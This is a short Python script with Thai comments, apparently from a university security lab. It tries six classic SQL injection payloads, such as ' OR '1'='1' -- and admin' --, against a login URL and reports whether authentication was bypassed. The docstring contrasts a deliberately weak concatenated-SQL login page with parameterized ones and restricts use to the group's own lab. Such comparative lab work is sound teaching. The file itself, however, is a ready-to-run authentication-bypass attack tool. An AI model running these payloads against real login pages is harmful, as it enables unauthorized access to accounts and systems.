#!/usr/bin/env python3
"""
A-03 (ทางเลือก 2): SQL Injection Authentication Bypass
คาดหวังผล: สำเร็จเฉพาะ Login Page 1 (Weak) ที่ใช้ SQL String Concatenation
ส่วน Page 2/3 ใช้ Parameterized Query จึงต้องล้มเหลว - ใช้เปรียบเทียบในรายงาน
ตัวอย่าง:
  python sqli_bypass.py --url http://192.168.1.10/Login1
  python sqli_bypass.py --url http://192.168.1.10/Login2
ใช้เฉพาะระบบ Lab ของกลุ่มตัวเองเท่านั้น
"""
import argparse
import time
from lab_common import new_session, try_login

PAYLOADS = [
    ("' OR '1'='1' -- ", "anything"),
    ("' OR 1=1 -- ", "anything"),
    ("user1' -- ", "anything"),
    ("admin' -- ", "anything"),
    ("' OR '1'='1' /*", "anything"),
    ("user1", "' OR '1'='1' -- "),
]


def main() -> None:
    ap = argparse.ArgumentParser(description="SQL Injection Auth Bypass สำหรับ Lab Grp2")
    ap.add_argument("--url", required=True)
    args = ap.parse_args()

    print(f"[*] Target: {args.url} | Payloads: {len(PAYLOADS)}")
    start = time.time()
    for i, (username, password) in enumerate(PAYLOADS, 1):
        result = try_login(new_session(), args.url, username, password)
        print(f"[{i}] username={username!r} password={password!r} -> {result}")
        if result == "SUCCESS":
            print(f"[+] BYPASS SUCCESS! payload username={username!r} (เข้าสู่ระบบได้โดยไม่รู้รหัสผ่านจริง)")
    elapsed = time.time() - start
    print(f"[*] Summary: attempts={len(PAYLOADS)} time={elapsed:.2f}s (ถ้าไม่มี BYPASS SUCCESS แปลว่าหน้านี้ป้องกัน SQL Injection ได้)")


if __name__ == "__main__":
    main()
